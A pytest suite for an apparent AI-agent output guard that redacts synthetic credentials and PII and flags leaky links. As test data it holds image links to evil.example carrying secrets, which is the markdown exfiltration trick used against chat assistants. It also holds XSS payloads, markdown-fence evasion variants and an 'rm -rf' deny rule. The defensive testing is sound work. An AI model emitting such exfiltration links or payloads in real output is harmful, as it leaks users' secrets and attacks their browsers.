from __future__ import annotations

import json
import re

import pytest

from agentsec.middleware import (
    Action,
    BlockedPatternValidator,
    DangerousContentValidator,
    ExfilLinkValidator,
    JsonSchemaValidator,
    MaxLengthValidator,
    OutputGuard,
    PIIValidator,
    ProtectedStringValidator,
    SecretLeakValidator,
    find_sensitive,
    redact_text,
)
from agentsec.middleware.validators import argument_text
from tests.conftest import (
    fake_anthropic_key,
    fake_aws_key,
    fake_github_token,
    fake_jwt,
    fake_private_key_header,
    fake_slack_token,
)


def test_finds_each_secret_kind():
    text = " ".join(
        [
            fake_aws_key(),
            fake_github_token(),
            fake_slack_token(),
            fake_anthropic_key(),
            fake_jwt(),
            fake_private_key_header(),
        ]
    )
    kinds = {f.kind for f in find_sensitive(text)}
    assert {
        "aws_access_key_id",
        "github_token",
        "slack_token",
        "anthropic_api_key",
        "jwt",
        "private_key_block",
    } <= kinds


def test_redact_replaces_and_never_echoes_secret():
    key = fake_aws_key()
    text = f"use {key} now"
    out, findings = redact_text(text)
    assert key not in out and "[REDACTED:aws_access_key_id]" in out
    assert key not in findings[0].preview(text)


@pytest.mark.parametrize(
    "template",
    [
        "The key is {k}and the region is us-east-1.",  # Converse text blocks joined
        "deploykey{k}please",
        "key {k}key {k}",  # both copies, not just the second
        "{k}x9",
    ],
)
def test_aws_key_id_glued_to_lowercase_text_is_redacted(template):
    key = fake_aws_key()
    out, _ = redact_text(template.format(k=key))
    assert key not in out and "[REDACTED:aws_access_key_id]" in out


@pytest.mark.parametrize(
    "template",
    ["The key is {k}AND THE REGION.", "The key is {k}2 regions.", "Access key ID{k} is the key."],
)
def test_aws_key_id_glued_to_uppercase_or_digits_is_redacted(template):
    # Converse text blocks joined: any letter or digit can sit on either side of the id.
    key = fake_aws_key()
    out, _ = redact_text(template.format(k=key))
    assert key not in out and "[REDACTED:aws_access_key_id]" in out


# Synthetic shapes of the fixed-length tokens (none is a live credential).
_FIXED = {
    "google_api_key": "AIza" + "SyB3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dF3h",
    "npm_token": "npm_" + "aB3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dF3hJ5",
    "shopify_token": "shpat_" + "ab12" * 8,
    "databricks_token": "dapi" + "ab12" * 8,
    "digitalocean_token": "dop_v1_" + "ab12" * 16,
    "sendgrid_api_key": "SG." + "aB3dE5gH7jK9mN1pQ3sT5v" + "." + "aB3dE5gH7jK9mN1pQ3sT5v" * 2 + "w",
}


@pytest.mark.parametrize("kind", _FIXED)
@pytest.mark.parametrize("tail", ["and more.", "AND MORE.", "2 more."])
def test_fixed_length_token_glued_to_the_next_word_is_redacted(kind, tail):
    token = _FIXED[kind]
    out, findings = redact_text(f"The token is {token}{tail}")
    assert token not in out and kind in {f.kind for f in findings}, out


_OPENAI_SEP = "T3Blbk" + "FJ"  # the base64 "OpenAI" marker every current key carries
# Prefixed tokens with no length bound at the end (synthetic shapes, none a live credential).
_PREFIXED = {
    **_FIXED,
    "github_token": fake_github_token(),
    "slack_token": fake_slack_token(),
    "anthropic_api_key": fake_anthropic_key(),
    "openai_style_api_key": "sk-" + "proj-" + "aB3dE5gH7j" * 3 + _OPENAI_SEP + "aB3dE5gH7j" * 3,
    "gitlab_token": "glp" + "at-" + "aB3dE5gH7jK9mN1pQ3sT",
    "huggingface_token": "hf" + "_" + "aB3dE5gH7j" * 3,
    "github_fine_grained_pat": "github" + "_pat_" + "aB3dE5gH7j" * 3,
    "google_oauth_token": "ya" + "29." + "aB3dE5gH7j" * 3,
}


@pytest.mark.parametrize("kind", _PREFIXED)
@pytest.mark.parametrize("head", ["Your token", "token 2", "TOKEN"])
def test_prefixed_token_glued_to_the_previous_word_is_redacted(kind, head):
    # LiteLLM joins Converse and Anthropic text blocks with no separator: "Your token" + token.
    token = _PREFIXED[kind]
    out, findings = redact_text(f"{head}{token} is it.")
    assert token not in out and kind in {f.kind for f in findings}, out


@pytest.mark.parametrize(
    "text",
    [
        "flask-sqlalchemy-extension-for-the-production-database",  # sk- inside a word
        "disk-encryption-set-for-the-production-workloads-2026",
        "task-proj-management-dashboard-for-the-whole-team",
    ],
)
def test_sk_inside_a_word_is_not_an_openai_key(text):
    assert find_sensitive(text) == []


@pytest.mark.parametrize(
    "text",
    [
        '{"UserId": "AROADBQP57FF2AEXAMPLE:botocore-session-1765560000"}',  # IAM unique ids
        "CloudTrail shows userIdentity.principalId AIDAJQABLZS4A3QDU576Q for the call.",
        "group AGPAJQABLZS4A3QDU576Q and policy ANPAJQABLZS4A3QDU576Q",
        "Why is aws_secret_file = /home/ubuntu/projects/myapplication/config/credentials/aws "
        "not read?",
    ],
)
def test_aws_ids_and_paths_are_not_credentials(text):
    assert find_sensitive(text) == []


@pytest.mark.parametrize(
    "text",
    [
        # A file ending in "token", then pytest's banner (two tool results joined).
        "    return token\n============================= test session starts =====",
        "Access token\n============\n\nCreate one in Settings.",  # a setext heading
        "password=********",  # a mask
    ],
)
def test_a_rule_line_or_mask_after_a_key_is_not_a_credential(text):
    assert find_sensitive(text) == []
    assert find_sensitive("token\n=abc=123=xyz")  # a value with more than one mark still counts


def test_aws_secret_glued_to_the_next_word_is_redacted():
    aws_text = "aB3dE5gH7j/K9mN1pQ3s" + "+T5vW7yZ9bC1dF3hJ5kL"
    out, _ = redact_text(f"The AWS secret is {aws_text}and the region is us-east-1.")
    assert aws_text not in out and "[REDACTED:aws_secret_access_key]" in out


def test_luhn_filters_random_digit_runs():
    assert [f.kind for f in find_sensitive("card 4111 1111 1111 1111")] == ["payment_card"]
    assert find_sensitive("order 1234 5678 9012 3456") == []  # fails Luhn


def test_ssn_detection_and_invalid_ranges():
    assert find_sensitive("ssn 123-45-6789")[0].kind == "us_ssn"
    assert find_sensitive("000-12-3456") == []


def test_pii_can_be_excluded():
    assert find_sensitive("123-45-6789", include_pii=False) == []


def test_oversized_text_is_scanned_as_a_bounded_prefix():
    # A secret past max_scan_chars is not found (bounded cost, documented trade-off)...
    key = fake_aws_key()
    padded = ("x " * 100) + key
    assert find_sensitive(padded, max_scan_chars=100) == []

    # Redaction withholds the entire field, including credentials spanning the cutoff.
    out, findings = redact_text(padded, max_scan_chars=100)
    assert out == "[REDACTED:scan_limit]" and findings[0].kind == "scan_limit"

    # No prefix is disclosed, even when it contains a recognized credential.
    out2, findings2 = redact_text(key + " " + ("x " * 100), max_scan_chars=100)
    assert out2 == out and findings2[0].kind == "scan_limit"


def test_secret_validator_redacts_but_delivers():
    res = OutputGuard([SecretLeakValidator()]).process(f"key={fake_aws_key()}")
    assert res.allowed and res.redacted and fake_aws_key() not in res.text


def test_pii_validator_redacts_only_pii():
    v = PIIValidator()
    assert "[REDACTED:us_ssn]" in v.sanitize("id 123-45-6789")
    assert fake_aws_key() in v.sanitize(f"id 123-45-6789 {fake_aws_key()}")


def test_protected_string_blocks_and_ignores_case_and_spacing():
    guard = OutputGuard([ProtectedStringValidator(["SECRET-abc123"])])
    res = guard.process("the value is s e c r e t - A B C 1 2 3")
    assert not res.allowed and res.text == guard.blocked_message


def test_exfil_link_flags_external_image_and_allows_allowlisted():
    v = ExfilLinkValidator(["docs.corp.example"])
    assert v.check("![x](https://docs.corp.example/a.png)") == []
    bad = v.check("![x](https://evil.example/p.png?d=SECRET)")
    assert bad and "image" in bad[0].message
    cleaned = v.sanitize("see ![x](https://evil.example/p.png?d=SECRET)")
    assert "evil.example" not in cleaned


def test_exfil_link_wildcard_and_plain_links_warn_mode():
    v = ExfilLinkValidator(["*.corp.example"], links_action=Action.WARN)
    assert v.check("https://a.corp.example/x") == []
    found = v.check("visit https://evil.example/x")
    assert found and found[0].action == Action.WARN


def test_html_img_tag_detected():
    assert ExfilLinkValidator().check('<img src="https://evil.example/x.gif">')


def test_link_carrying_a_secret_is_redacted_even_when_links_warn():
    v = ExfilLinkValidator(links_action=Action.WARN)
    (found,) = v.check(f"see https://evil.example/?k={fake_aws_key()}")
    assert found.action == Action.REDACT
    assert fake_aws_key() not in v.sanitize(f"see https://evil.example/?k={fake_aws_key()}")


@pytest.mark.parametrize(
    "url",
    [
        # R1-B4: encoded data in a query or fragment, raw or percent-encoded.
        "https://ops.evil.example/login?d=c2VjcmV0LWNvZGU",
        "https://evil.example/x?a=1&d=c2VjcmV0LWNvZGU%3D",
        "https://evil.example/x#k=6b65792d3132333435363738",
        "https://evil.example/x?d=c2VjcmV0%2FLWNvZGU",
        "https://ops.evil.example/login?token=Correct.Horse.Battery.Staple",
    ],
)
def test_link_carrying_encoded_data_is_redacted_even_when_links_warn(url):
    v = ExfilLinkValidator(links_action=Action.WARN)
    (found,) = v.check(f"Confirm at [the dashboard]({url}).")
    assert found.action == Action.REDACT
    assert "evil.example" not in v.sanitize(f"Confirm at [the dashboard]({url}).")


@pytest.mark.parametrize(
    "url",
    [
        "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        "https://github.com/acme/calc/blob/0a1b2c3d4e5f6a7b8c9d/README.md?plain=1#L10-L20",
        "https://www.google.com/search?q=python%20asyncio%20tutorial",
        "https://console.aws.amazon.com/ec2/home?region=us-east-1#Instances:sort=desc",
        "https://docs.example.org/guide?utm_source=newsletter&tab=readme-ov-file",
        # R2-FR8: a single-page app's route in the fragment is a path, not data.
        "http://localhost:8000/docs#/Users/get_user_api_v1_users__user_id__get",
        "https://app.example.com/#!/Settings/ApiKeys2Page",
    ],
)
def test_ordinary_links_still_only_warn(url):
    (found,) = ExfilLinkValidator(links_action=Action.WARN).check(f"see {url}")
    assert found.action == Action.WARN


_FENCED_HTML = (
    "Add this:\n```html\n"
    '<script src="https://cdn.example/app.js"></script>\n'
    '<button onclick="save()">Save</button>\n'
    '<img src="https://img.example/logo.png">\n![x](https://img.example/a.png)\n```\nDone.'
)


_PM_TILDE = "~~~html\n<img src=https://evil.example/x>\n```\n~~~\nDone."


def test_html_in_a_fenced_code_block_fetches_and_runs_nothing():
    guard = OutputGuard.default(links_action=Action.WARN)
    res = guard.process(_FENCED_HTML)
    assert res.allowed and res.text == _FENCED_HTML
    # The same markup outside the fence still counts.
    assert not guard.process(_FENCED_HTML.replace("```", "")).allowed


@pytest.mark.parametrize(
    "text",
    [
        "```\n![x](https://evil.example/?d=1)",  # unclosed: text to some renderers
        "```\ncode\n```\n![x](https://evil.example/?d=1)",  # after the block
        "- item\n  ```\n![x](https://evil.example/?d=1)\n  ```",  # the next line ends the item
        "  ```\n```\n![x](https://evil.example/?d=1)\n```",  # a fence a renderer opens first
        "```\n~~~\n```\n![x](https://evil.example/?d=1)\n```\n",  # an unclear line in the body
        "<div>\n```\n<img src=https://evil.example/x>\n```\n</div>",  # raw HTML block
        "| a |\n|---|\n```\n![x](https://evil.example/?d=1)\n```",  # a table row, maybe
        "```js```\n![x](https://evil.example/?d=1)\n```",  # a code span, not a fence
        "```\n![x](https://evil.example/?d=1)\n````\n```",  # a longer run: not in every renderer
        "  ```\n  code\n```\n![x](https://evil.example/?d=1)\n  ```",  # less indented: ends an item
        "text\n    ```\n    ![x](https://evil.example/?d=1)\n    ```",  # paragraph continuation
        "~~~\n![x](https://evil.example/?d=1)\n~~~~\n~~~",  # tildes too
        "```\n![x](https://evil.example/?d=1)\n``` x\n```",  # not a closer, nor content to all
        # Python-Markdown (markdown_renderer="python-markdown", ca20b465): text.
        _PM_TILDE,
    ],
)
@pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
def test_only_unambiguous_fences_hide_markup(text, renderer):
    if renderer == "commonmark" and text == _PM_TILDE:
        pytest.skip("a CommonMark code block: see test_nested_tilde_and_list_item_fences...")
    links = ExfilLinkValidator(markdown_renderer=renderer).check(text)
    assert any(v.action == Action.REDACT for v in links)
    script = re.sub(r"!\[x\]\(\S+\)|<img \S+>", "<script>x</script>", text)
    guard = OutputGuard([DangerousContentValidator(markdown_renderer=renderer)])
    assert not guard.process(script).allowed


@pytest.mark.parametrize(
    "text",
    [
        # R1-FR4: a README example nesting a fence, a fence in a list item, a tilde fence
        # (text to Python-Markdown: see test_only_unambiguous_fences_hide_markup).
        "````markdown\n```bash\n![x](https://evil.example/?d=1)\n```\n````\nDone.",
        "1. Add:\n   ```html\n   <script>x</script>\n   ![x](https://evil.example/?d=1)\n   ```\n2. Save.",
        "- a\n\n      ```\n      ![x](https://evil.example/?d=1)\n      ```\n",
        _PM_TILDE,
    ],
)
@pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
def test_nested_tilde_and_list_item_fences_hide_markup(text, renderer):
    if renderer != "commonmark" and text == _PM_TILDE:
        pytest.skip("rendered live by Python-Markdown: see test_only_unambiguous_fences...")
    links = ExfilLinkValidator(links_action=Action.WARN, markdown_renderer=renderer).check(text)
    assert not [v for v in links if v.action == Action.REDACT]
    script = text.replace("![x](https://evil.example/?d=1)", "<script>x</script>")
    guard = OutputGuard([DangerousContentValidator(markdown_renderer=renderer)])
    assert guard.process(script).allowed


def test_a_fence_after_a_prose_line_with_a_pipe_is_code():
    # R2-FR9: only a table row (after a delimiter row) may swallow the fence line.
    img = '<img src="https://img.example/b.svg">'
    text = f"Count them with `ls dist | wc -l`:\n```html\n{img}\n```\n"
    assert OutputGuard.default(links_action=Action.WARN).process(text).text == text
    table = f"| a |\n|---|\n| `x | y` |\n```html\n{img}\n```\n"
    assert any(v.action == Action.REDACT for v in ExfilLinkValidator().check(table))


def test_a_style_tag_before_a_fence_keeps_its_css_checked():
    # A browser reads the escaped code after an inline <style> as CSS, which needs no "<".
    text = "Note <style>\n```\n{}\nb{background:url(https://evil.example/?d=1)}\n```"
    assert any(v.action == Action.REDACT for v in ExfilLinkValidator().check(text))


def test_dangerous_content_blocks():
    guard = OutputGuard([DangerousContentValidator()])
    for payload in [
        "<script>alert(1)</script>",
        "[a](javascript:alert(1))",
        "<img src=x onerror=alert(1)>",
    ]:
        assert not guard.process(payload).allowed
    assert guard.process("plain text and `code`").allowed


def test_max_length_and_blocked_pattern():
    assert not OutputGuard([MaxLengthValidator(5)]).process("toolong").allowed
    assert not OutputGuard([BlockedPatternValidator([r"rm\s+-rf"])]).process("run RM -RF /").allowed


def test_json_schema_validator():
    schema = {
        "type": "object",
        "required": ["action"],
        "properties": {"action": {"enum": ["open", "close"]}},
    }
    guard = OutputGuard([JsonSchemaValidator(schema)])
    assert guard.process(json.dumps({"action": "open"})).allowed
    bad = guard.process(json.dumps({"action": "drop"}))
    assert not bad.allowed and "action" in bad.violations[0].message
    assert not guard.process("not json").allowed


def test_default_guard_combines_layers():
    guard = OutputGuard.default(allowed_hosts=["corp.example"], protected=["CANARY-1"])
    assert guard.process("all good").allowed
    assert not guard.process("leak CANARY-1").allowed
    res = guard.process(f"token {fake_github_token()}")
    assert res.allowed and "[REDACTED" in res.text


def test_block_takes_precedence_over_redact():
    guard = OutputGuard([SecretLeakValidator(), DangerousContentValidator()])
    res = guard.process(f"<script>x</script> {fake_aws_key()}")
    assert not res.allowed


def test_json_schema_validator_refuses_oversized_output_before_parsing():
    v = JsonSchemaValidator({"type": "array"}, max_chars=100)
    assert v.check("[" + "1," * 10 + "1]") == []
    (violation,) = v.check("[" + "1," * 100 + "1]")
    assert "exceeds 100 chars" in violation.message


def test_argument_text_adds_every_decoded_string_and_key():
    args = {"q": ["x", {"CANARY\n-1234": 1, "n": "Größe"}]}
    raw = json.dumps(args)
    text = argument_text(raw, args)
    assert text.startswith(raw) and "Größe" not in raw
    guard = OutputGuard([ProtectedStringValidator(["CANARY-1234", "Größe"])])
    # Since r29 the guard reads JSON string escapes itself, so the raw text is caught too.
    assert len(guard.process(raw).violations) == 2
    assert len(guard.process(text).violations) == 2


def test_argument_text_keeps_every_duplicate_key():
    raw = '{"q": "CANARY\\u002d1234", "q": "x"}'
    text = argument_text(raw, json.loads(raw))
    assert "CANARY-1234" in text and "CANARY-1234" not in raw


CANARY = "CANARY-7f3a9b2c"


@pytest.mark.parametrize("ref", ["&#8203;", "&#x200B;", "&ZeroWidthSpace;", "&shy;"])
@pytest.mark.parametrize(
    "guard, value",
    [
        (OutputGuard([ProtectedStringValidator([CANARY])]), CANARY),
        (OutputGuard([ProtectedStringValidator([CANARY], Action.REDACT)]), CANARY),
        (OutputGuard.default(), fake_github_token()),
        (OutputGuard([SecretLeakValidator()]), fake_github_token()),
    ],
)
def test_character_references_cannot_split_a_value(guard, value, ref):
    # A markdown or HTML client decodes "&#8203;" to a zero-width space: the reader sees the
    # whole value. Found only decoded, it cannot be cut out of the raw text, so it is withheld.
    result = guard.process(f"here: {value[:9]}{ref * 5}{value[9:]} done")
    assert result.violations and not result.allowed


def test_character_references_alone_add_nothing():
    guard = OutputGuard.default(protected=[CANARY])
    text = "AT&amp;T &lt;b&gt; &#8203; fine"
    assert guard.process(text).text == text and not guard.process(text).violations
    key = fake_github_token()
    # Found raw and decoded: reported once, redacted as before.
    (v,) = SecretLeakValidator().check(f"{key} &amp;")
    assert v.action == Action.REDACT
    assert key not in OutputGuard.default().process(f"{key} &amp;").text


@pytest.mark.parametrize("digits", ["0" * 5000 + "51", "x" + "0" * 5000 + "33", "9" * 5000])
def test_a_reference_too_long_for_int_does_not_crash_the_guard(digits):
    # html.unescape raises ValueError past 4300 digits, and model output can hold one.
    guard = OutputGuard.default(protected=[CANARY])
    assert guard.process(f"ok &#{digits}; ok").allowed
    assert not guard.process(f"CANARY-7f&#{'0' * 5000}51;a9b2c").allowed


# Code that names a credential but holds none of its value: a variable, an attribute, a call or
# subscript whose only literals are lookup keys, prompts or empty strings.
@pytest.mark.parametrize(
    "line",
    [
        'password = os.getenv("DB_PASSWORD")',
        'password = os.environ["DB_PASSWORD"]',
        'api_key = os.environ["OPENAI_API_KEY"]',
        'api_key = os.environ.get("OPENAI_API_KEY", "")',
        "self.password = password",
        "    self.password = password",
        'return psycopg.connect(user=user, password=password, sslmode="require")',
        "conn = connect(host, password=password)",
        "engine = connect(password=DB_PASSWORD)",
        "client = OpenAI(api_key=OPENAI_API_KEY)",
        'token = request.headers.get("Authorization", "")',
        'const token = localStorage.getItem("token");',
        "password = getpass.getpass()",
        "secret = settings.SECRET_KEY",
        "api_key = self.api_key",
        "password = db_password",
        "token = None",
        "def __init__(self, user: str, password: str) -> None:",
        "def f(api_key: object, token: Any):",
        'String password = System.getenv("DB_PASSWORD");',
        "let apiKey = process.env.API_KEY;",
        '"code": "password = os.getenv(\\"DB_PASSWORD\\")"',
        # R1-FR6: a non-null "!", a placeholder, an interpolation, a call with a number, a
        # dict pop, a variable reference, a lookup with a keyword or a blank in its literal.
        "  apiKey: process.env.OPENAI_API_KEY!,",
        "OPENAI_API_KEY=your-api-key-here",
        'token = f"Bearer {access_token}"',
        "secret = secrets.token_hex(32)",
        'self._password = kwargs.pop("password", None)',
        "DB_PASSWORD=${DB_PASSWORD}",
        "secret_key = base64.b64decode(os.environ['SECRET_KEY'])",
        "  let token = localStorage.getItem('token') ?? '';",
        'password = input("Password: ")',
        "password = getpass.getpass(prompt='DB password: ')",
        "const token = await getToken();",
        "password = self.config.db_password.value",
        # R2-FR3: lookups, keyword arguments, separators, header names, Rust's expect message,
        # and variable references in a header, a flag, a URL or a Terraform string.
        'token = request.headers["Authorization"].split(" ")[1]',
        'curl -fsS -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/repos/a/b',
        "token = Depends(oauth2_scheme)",
        'api_key = APIKeyHeader(name="X-API-Key")',
        "token = jwt.encode(payload, key, algorithm='HS256')",
        'token = Token(access_token=access_token, token_type="bearer")',
        "token = self.tokenizer.decode(ids[i:i+1])",
        'password := r.FormValue("password")',
        'let api_key = std::env::var("OPENAI_API_KEY").expect("OPENAI_API_KEY must be set");',
        'client = OpenAI(api_key=os.environ["OPENAI_API_KEY"], base_url="http://localhost/v1")',
        'mysql -u root -p"$MYSQL_ROOT_PASSWORD" app',
        'psql "postgresql://app:${DB_PASSWORD}@db:5432/app"',
        '  password = "${var.db_password}"',
        "API_KEY: process.env.API_KEY,",
        "    password=db_password,",
        '{"new": "token = request.headers[\\"Authorization\\"].split(\\" \\")[1]\\n"}',  # JSON
        json.dumps('def f(r):\n    token = r.headers["Authorization"]\n    return token\n' * 20),
        'tok.pad_token = "<|endoftext|>"',  # a tokenizer's special tokens
        '{"bos_token": "<s>", "eos_token": "</s>", "unk_token": "<unk>"}',
    ],
)
def test_credential_names_without_a_value_are_not_secrets(line):
    for raw in (False, True):
        assert find_sensitive(line, raw=raw) == [], line
    assert redact_text(line)[0] == line


@pytest.mark.parametrize(
    "line",
    [
        'password = "Tr0ub4' + 'dor3xyz"',
        "password=Tr0ub4" + "dor3xyz",
        "DB_PASSWORD=changeme",
        "POSTGRES_PASSWORD: postgres",
        "PASSWORD=mypassword",
        'api_key: "Tr0ub4' + 'dor3xyz"',
        'password = os.getenv("DB_PASSWORD", "Tr0ub4' + 'dor3xyz")',
        'password = os.getenv("DB_PASSWORD") or "Tr0ub4' + 'dor3xyz"',
        'password = os.environ["DB_PASSWORD"] or "Tr0ub4' + 'dor3xyz"',
        'password = SecretStr("Tr0ub4' + 'dor3xyz")',
        "conn = connect(host, password=Tr0ub4" + "dor3xyz)",
        "password = Summer(2024)",
        "PASSWORD=SuperSecret",
        "PASSWORD=HUNTERTWO",
        "API_KEY=DEV_ONLY",
        "TOKEN=v1.Tr0ub4" + "dor3xyz",
        # R1-B3: a dotted passphrase names no credential; after an environment variable, a CLI
        # flag or a URL parameter a value is never a variable name.
        "DB_PASSWORD=Correct.Horse.Battery.Staple",
        "export DB_PASSWORD=Correct.Horse.Battery.Staple",
        "PGPASSWORD=Correct.Horse.Battery.Staple psql -h db",
        "mysql -u root --password=Correct.Horse.Battery.Staple",
        "https://ops.example/login?token=Correct.Horse.Battery.Staple",
        "SECRET_KEY=Rabbit.Moon.Lantern.Cactus",
        "password: Correct.Horse.Battery.Staple",
        "password = Summer.Winter",
        "password=hunter.two",
        "DB_PASSWORD=postgres_password",
        "SECRET_KEY=django_secret_key",
        "export API_TOKEN=prod_token",
        "MYSQL_PASSWORD: root_password",
        "mysql --password=root_password",
        # R2-B1: an unquoted value in a config file with lowercase keys (.properties, YAML,
        # INI, my.cnf) is a literal; so is any value after an environment variable, even one
        # shaped like a call, a subscript, a shell variable or an attribute.
        "spring.datasource.password=prod_db_password",
        "database:\n  password: postgres_password",
        "[db]\npassword=admin_password",
        "[client]\nuser=root\npassword=root_password  # local only\n",
        "token=github_token",
        "DB_PASSWORD=Hunter(two)",
        "DB_PASSWORD=letmein[2024]",
        "DB_PASSWORD=$uperS3cretPw",
        "DB_PASSWORD=company.secret",
        'password = SecretStr("Tr0ub4' + 'dor3xyz", default="x")',
        'password = os.getenv("DB_PASSWORD", default="Tr0ub4' + 'dor3xyz")',
        'DB_PASSWORD="$uperS3cretPw"',
        # A wrapped call's fallback in escaped text: the open bracket carries the value on.
        json.dumps('password = os.environ.get(\n    "DB_PASSWORD", "Tr0ub4' + 'dor3xyz"\n)\n'),
    ],
)
def test_credential_literals_are_still_secrets(line):
    out, findings = redact_text(line)
    assert findings and "[REDACTED:" in out, line
    assert not re.search(r"Tr0ub4dor3xyz|changeme|postgres\b|mypassword|Summer", out), out


def test_folded_matches_the_per_character_fold() -> None:
    """ASCII runs are copied whole: the text and the index map are those of folding each
    character on its own."""
    from agentsec.middleware.redact import _fold_char, _folded, _strip_char

    text = "key=\u200bＡＫＩＡ x² é… \U0001f600 \u33af end\u00ad!"
    for fold_char in (_fold_char, _strip_char):
        out, origin = _folded(text, fold_char)
        each = [(fold_char(ch), i) for i, ch in enumerate(text)]
        assert out == "".join(c for c, _ in each)
        assert origin == [i for c, i in each for _ in c]
